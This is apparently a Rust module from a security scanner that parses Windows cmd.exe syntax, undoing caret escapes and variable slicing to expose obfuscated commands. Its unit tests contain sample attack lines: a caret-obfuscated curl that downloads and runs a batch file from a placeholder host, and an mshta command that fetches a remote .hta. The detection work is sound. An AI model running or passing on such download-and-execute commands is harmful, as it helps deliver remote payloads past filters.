//! Dedicated pure-Rust `cmd.exe` lexer and command parser.
//!
//! Handles Windows `cmd.exe` syntax that POSIX/PowerShell grammars misparse:
//! - `^` caret escape splitting (`c^u^r^l`, `m^s^h^t^a`)
//! - `set VAR=value` assignments and `%VAR%` / `%VAR:~offset,len%` slicing
//! - `cmd /c"..."` glued quoted payloads, pipelines (`|`), `&&`, `||`, `&`, and redirections (`>`)

use std::collections::HashMap;

use crate::types::ObfuscationKind;

#[derive(Debug, Clone)]
pub(crate) struct CmdCommand {
    pub tokens: Vec<String>,
    pub redirect_out: Option<String>,
    pub piped_to_next: bool,
    pub obfuscations: Vec<ObfuscationKind>,
}

#[derive(Debug, Clone, Default)]
pub(crate) struct CmdScript {
    pub commands: Vec<CmdCommand>,
    pub obfuscations: Vec<ObfuscationKind>,
    pub budget_exceeded: bool,
}

/// Parse a Windows `cmd.exe` command line or batch snippet into structured commands with
/// caret escapes stripped and simple `set` / `%VAR:~offset,len%` expansions evaluated.
pub(crate) fn parse_cmd(input: &str) -> CmdScript {
    let mut script = CmdScript::default();
    let mut env: HashMap<String, String> = HashMap::new();
    env.insert("comspec".into(), r"C:\Windows\System32\cmd.exe".into());
    env.insert("systemroot".into(), r"C:\Windows".into());
    env.insert("windir".into(), r"C:\Windows".into());

    let segments = split_cmd_segments(input);
    for (raw_seg, piped_to_next) in segments {
        let mut seg_obf = Vec::new();
        let expanded = expand_cmd_vars(&raw_seg, &env, &mut seg_obf);
        let (un_careted, had_caret) = strip_carets(&expanded);
        if had_caret {
            push_unique(&mut seg_obf, ObfuscationKind::CaretEscape);
            push_unique(&mut script.obfuscations, ObfuscationKind::CaretEscape);
        }
        for o in &seg_obf {
            push_unique(&mut script.obfuscations, *o);
        }

        let (tokens, redirect_out) = tokenize_cmd_segment(&un_careted);
        if tokens.is_empty() {
            continue;
        }

        // Track `set VAR=value` or `set "VAR=value"`
        if tokens[0].eq_ignore_ascii_case("set") && tokens.len() >= 2 {
            let rest = un_careted
                .trim_start()
                .get(3..)
                .unwrap_or("")
                .trim()
                .trim_matches('"');
            if let Some((k, v)) = rest.split_once('=') {
                let key = k.trim().to_ascii_lowercase();
                if !key.is_empty() && key.len() <= 64 {
                    if v.len() <= 2048 && (env.len() < 64 || env.contains_key(&key)) {
                        env.insert(key, v.to_string());
                    } else {
                        script.budget_exceeded = true;
                    }
                }
            }
        }

        script.commands.push(CmdCommand {
            tokens,
            redirect_out,
            piped_to_next,
            obfuscations: seg_obf,
        });
    }

    script
}

fn split_cmd_segments(input: &str) -> Vec<(String, bool)> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut in_double = false;

    while i < n {
        let b = bytes[i];
        if b == b'^' && !in_double && i + 1 < n {
            cur.push('^');
            let next_ch = input[i + 1..].chars().next().unwrap();
            cur.push(next_ch);
            i += 1 + next_ch.len_utf8();
            continue;
        }
        if b == b'"' {
            in_double = !in_double;
            cur.push('"');
            i += 1;
            continue;
        }
        if !in_double {
            if b == b'\n' || b == b'\r' || b == b';' {
                if !cur.trim().is_empty() {
                    out.push((std::mem::take(&mut cur), false));
                } else {
                    cur.clear();
                }
                i += 1;
                continue;
            }
            if b == b'|' {
                if i + 1 < n && bytes[i + 1] == b'|' {
                    if !cur.trim().is_empty() {
                        out.push((std::mem::take(&mut cur), false));
                    }
                    i += 2;
                    continue;
                }
                if !cur.trim().is_empty() {
                    out.push((std::mem::take(&mut cur), true));
                }
                i += 1;
                continue;
            }
            if b == b'&' {
                let step = if i + 1 < n && bytes[i + 1] == b'&' { 2 } else { 1 };
                if !cur.trim().is_empty() {
                    out.push((std::mem::take(&mut cur), false));
                }
                i += step;
                continue;
            }
        }
        let ch = input[i..].chars().next().unwrap();
        cur.push(ch);
        i += ch.len_utf8();
    }
    if !cur.trim().is_empty() {
        out.push((cur, false));
    }
    out
}

fn expand_cmd_vars(
    input: &str,
    env: &HashMap<String, String>,
    obf: &mut Vec<ObfuscationKind>,
) -> String {
    if !input.contains('%') {
        return input.to_string();
    }
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;

    while i < n {
        if bytes[i] == b'%'
            && let Some(rel_end) = input[i + 1..].find('%')
        {
            let inner = &input[i + 1..i + 1 + rel_end];
            if !inner.is_empty() && inner.len() <= 64 && !inner.contains(char::is_whitespace) {
                if let Some((var, slice_spec)) = inner.split_once(":~") {
                    if let Some(val) = env.get(&var.to_ascii_lowercase())
                        && let Some(sliced) = eval_cmd_slice(val, slice_spec)
                    {
                        out.push_str(&sliced);
                        push_unique(obf, ObfuscationKind::EnvVarSlice);
                        i += rel_end + 2;
                        continue;
                    }
                } else if let Some(val) = env.get(&inner.to_ascii_lowercase()) {
                    out.push_str(val);
                    push_unique(obf, ObfuscationKind::VariableFold);
                    i += rel_end + 2;
                    continue;
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn eval_cmd_slice(val: &str, spec: &str) -> Option<String> {
    let chars: Vec<char> = val.chars().collect();
    let len = chars.len() as isize;
    let (start_s, count_opt) = match spec.split_once(',') {
        Some((a, b)) => (a, Some(b)),
        None => (spec, None),
    };
    let mut start: isize = start_s.trim().parse().ok()?;
    if start < 0 {
        start = (len + start).max(0);
    }
    if start >= len {
        return Some(String::new());
    }
    let end = match count_opt {
        None => len,
        Some(c_str) => {
            let c: isize = c_str.trim().parse().ok()?;
            if c < 0 {
                (len + c).max(start)
            } else {
                (start + c).min(len)
            }
        }
    };
    Some(chars[start as usize..end as usize].iter().collect())
}

fn strip_carets(input: &str) -> (String, bool) {
    if !input.contains('^') {
        return (input.to_string(), false);
    }
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut in_double = false;
    let mut stripped = false;

    while i < n {
        let b = bytes[i];
        if b == b'"' {
            in_double = !in_double;
            out.push('"');
            i += 1;
            continue;
        }
        if b == b'^' && !in_double && i + 1 < n {
            let next = bytes[i + 1];
            // Ignore git revision carets like `HEAD^1` (letter before `^` and digit after `^`)
            let is_git_rev_caret = i > 0 && bytes[i - 1].is_ascii_alphabetic() && next.is_ascii_digit();
            if !is_git_rev_caret
                && (next.is_ascii_alphanumeric()
                    || matches!(next, b'/' | b':' | b'.' | b'-' | b'_' | b'|' | b'&' | b'>' | b'<'))
            {
                stripped = true;
                out.push(next as char);
                i += 2;
                continue;
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    (out, stripped)
}

fn tokenize_cmd_segment(seg: &str) -> (Vec<String>, Option<String>) {
    let mut tokens = Vec::new();
    let mut redirect_out = None;
    let mut cur = String::new();
    let mut in_double = false;
    let mut next_is_redirect = false;
    let bytes = seg.as_bytes();
    let n = bytes.len();
    let mut i = 0;

    let flush = |cur: &mut String,
                 tokens: &mut Vec<String>,
                 next_is_redirect: &mut bool,
                 redirect_out: &mut Option<String>| {
        if !cur.is_empty() {
            let tok = std::mem::take(cur);
            if *next_is_redirect {
                *redirect_out = Some(tok);
                *next_is_redirect = false;
            } else {
                tokens.push(tok);
            }
        }
    };

    while i < n {
        let b = bytes[i];
        if b == b'"' {
            in_double = !in_double;
            i += 1;
            continue;
        }
        if !in_double && b.is_ascii_whitespace() {
            flush(&mut cur, &mut tokens, &mut next_is_redirect, &mut redirect_out);
            i += 1;
            continue;
        }
        if !in_double && b == b'#' && (i == 0 || bytes[i - 1].is_ascii_whitespace()) {
            // Trailing inline comment (`msiexec /i setup.msi # see https://docs.example`)
            break;
        }
        if !in_double && b == b'>' {
            flush(&mut cur, &mut tokens, &mut next_is_redirect, &mut redirect_out);
            next_is_redirect = true;
            if i + 1 < n && bytes[i + 1] == b'>' {
                i += 2;
            } else {
                i += 1;
            }
            continue;
        }
        let ch = seg[i..].chars().next().unwrap();
        cur.push(ch);
        i += ch.len_utf8();
    }
    flush(&mut cur, &mut tokens, &mut next_is_redirect, &mut redirect_out);
    (tokens, redirect_out)
}

fn push_unique(vec: &mut Vec<ObfuscationKind>, kind: ObfuscationKind) {
    if !vec.contains(&kind) {
        vec.push(kind);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_caret_evasion_and_env_slicing() {
        let script = parse_cmd("cmd /c c^u^r^l -s http://drop.example/a.bat -o a.bat && a.bat");
        assert_eq!(script.commands.len(), 2);
        assert_eq!(script.commands[0].tokens[2], "curl");
        assert_eq!(script.commands[1].tokens[0], "a.bat");
        assert!(script.obfuscations.contains(&ObfuscationKind::CaretEscape));

        let sliced = parse_cmd("set u=http://drop.example/a.hta && m^s^h^t^a %u%");
        assert_eq!(sliced.commands.len(), 2);
        assert_eq!(sliced.commands[1].tokens, vec!["mshta", "http://drop.example/a.hta"]);
    }
}
